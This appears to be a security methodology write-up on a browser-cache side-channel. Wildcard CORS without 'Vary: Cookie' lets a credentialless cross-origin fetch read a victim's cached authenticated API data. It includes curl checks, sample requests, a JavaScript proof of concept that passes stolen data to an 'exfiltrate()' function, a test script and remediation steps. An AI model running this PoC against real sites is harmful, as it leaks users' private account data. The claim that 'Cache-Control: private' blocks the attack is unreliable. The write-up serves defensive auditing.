# Browser Cache Side-Channel via Wildcard CORS Without Vary: Cookie

Severity: P3 (reading authenticated cached API responses unauthenticated)
Vulnerability Class: XS-Leak — Browser cache side-channel + CORS wildcard misuse
Chromium issue: https://bugs.chromium.org/p/chromium/issues/detail?id=988319 (classified as server-side bug, won't fix)

## Overview

Endpoint sets `Access-Control-Allow-Origin: *` on authenticated responses without `Vary: Cookie` → browser cache doesn't partition by auth state. Attacker page issues credentialless fetch → browser serves authenticated response from cache → `ACAO: *` permits cross-origin read of full body. CORS credential restriction bypassed via shared cache.

---

## Indicators of Vulnerability

- Endpoint returns `Access-Control-Allow-Origin: *` on user-specific or authenticated data
- Response missing `Vary: Cookie` (or `Vary: Authorization`)
- Response cacheable (no `Cache-Control: no-store` or `private`)
- Same browser instance used by authenticated victim and attacker page

```bash
# Check for wildcard CORS on authenticated endpoints
curl -s -I -H "Cookie: session=VALID_SESSION" https://target.example.com/api/me
# Vulnerable indicators:
#   Access-Control-Allow-Origin: *
#   (no Vary: Cookie header)
#   Cache-Control: public  OR  no cache-control directives at all

# Confirm cacheability — absence of these = may be cached:
#   Cache-Control: no-store
#   Cache-Control: private
#   Pragma: no-cache
```

---

## Exploitation Methodology

### Normal CORS Restriction

- `ACAO: *` + `ACAC: false` blocks credentialed cross-origin XHR reads
- `fetch(url, {credentials: "include"})` blocked when `ACAO: *` (wildcard + credentials = mutually exclusive)

### Cache Bypass Attack Flow

1. Victim visits target normally → browser caches authenticated response.
2. Attacker page fetches same URL with `credentials: "omit"` — no cookies sent.
3. Browser serves cached authenticated response (no `Vary: Cookie` → same cache entry).
4. `ACAO: *` permits attacker JS to read full body.

### Preconditions

- Target endpoint: `ACAO: *` on authenticated response
- Victim visited endpoint recently → response in browser cache
- Victim and attacker share same browser instance
- Attacker can get victim to visit malicious page

---

## Example Requests and Responses

### Victim's Authenticated Request (Warms Cache)

```
GET /api/account/profile HTTP/1.1
Host: target.example.com
Cookie: session=abc123xyz

HTTP/1.1 200 OK
Content-Type: application/json
Access-Control-Allow-Origin: *
Cache-Control: max-age=300
# MISSING: Vary: Cookie  <-- vulnerability

{"userId": 9001, "email": "victim@example.com", "role": "admin", ...}
```

### Attacker's Credentialless Fetch (Reads from Cache)

```
GET /api/account/profile HTTP/1.1
Host: target.example.com
# No Cookie header — credentials: "omit"

# Browser serves from cache (same URL, no Vary: Cookie partitioning)
HTTP/1.1 200 OK  [FROM CACHE]
Access-Control-Allow-Origin: *

{"userId": 9001, "email": "victim@example.com", "role": "admin", ...}
# Full authenticated response body readable cross-origin
```

### Attacker PoC

```javascript
fetch("https://target.example.com/api/account/profile", {credentials: "omit"})
  .then(r => r.text())
  .then(data => {
    // data = victim's authenticated response from browser cache
    exfiltrate(data);
  });
```

---

## Validation and Impact Demonstration

### Step-by-Step Confirmation

1. Log into `target.example.com` as test user.
2. Navigate to/fetch target API endpoint to warm cache.
3. Open attacker-controlled page (second tab or `window.open`).
4. From attacker page, fetch same endpoint `credentials: "omit"`.
5. Confirm response body contains authenticated user's data.

```javascript
async function testCacheBypass(targetUrl) {
    const resp = await fetch(targetUrl, {
        credentials: "omit",
        cache: "force-cache"
    });
    const body = await resp.text();
    console.log("Status:", resp.status);
    console.log("ACAO header:", resp.headers.get("access-control-allow-origin"));
    console.log("Vary header:", resp.headers.get("vary")); // Should be absent or missing "Cookie"
    console.log("Body:", body); // Authenticated data if vulnerable
    return body;
}

testCacheBypass("https://target.example.com/api/account/profile");
```

### CORS Header Analysis

| Header Combination | Vulnerable? | Notes |
|---|---|---|
| `ACAO: *` + no `Vary: Cookie` | Yes | Cache not partitioned by auth state |
| `ACAO: *` + `Vary: Cookie` | No | Cache treats cookie/no-cookie as distinct entries |
| `ACAO: https://target.example.com` + any | No | Wildcard required for credentialless read |
| `ACAO: *` + `Cache-Control: no-store` | No | Response not cached |
| `ACAO: *` + `Cache-Control: private` | No | Not served from shared cache |

---

## Key Takeaways

- `ACAO: *` incompatible with authenticated endpoints unless responses non-cacheable or use `Vary: Cookie`.
- Root fix: add `Vary: Cookie` to any endpoint using wildcard CORS with auth-state-dependent data.
- Alternative: replace `ACAO: *` with explicit origin allowlist + `ACAC: true` for authenticated endpoints.
- `Cache-Control: no-store` or `private` also prevents attack but may affect performance.
- Browser vendors classify as server-side misconfiguration — remediation falls on application.
- Audit: all API endpoints with `ACAO: *` on authenticated responses; verify `Vary: Cookie` present; automated scanners may miss this combination.
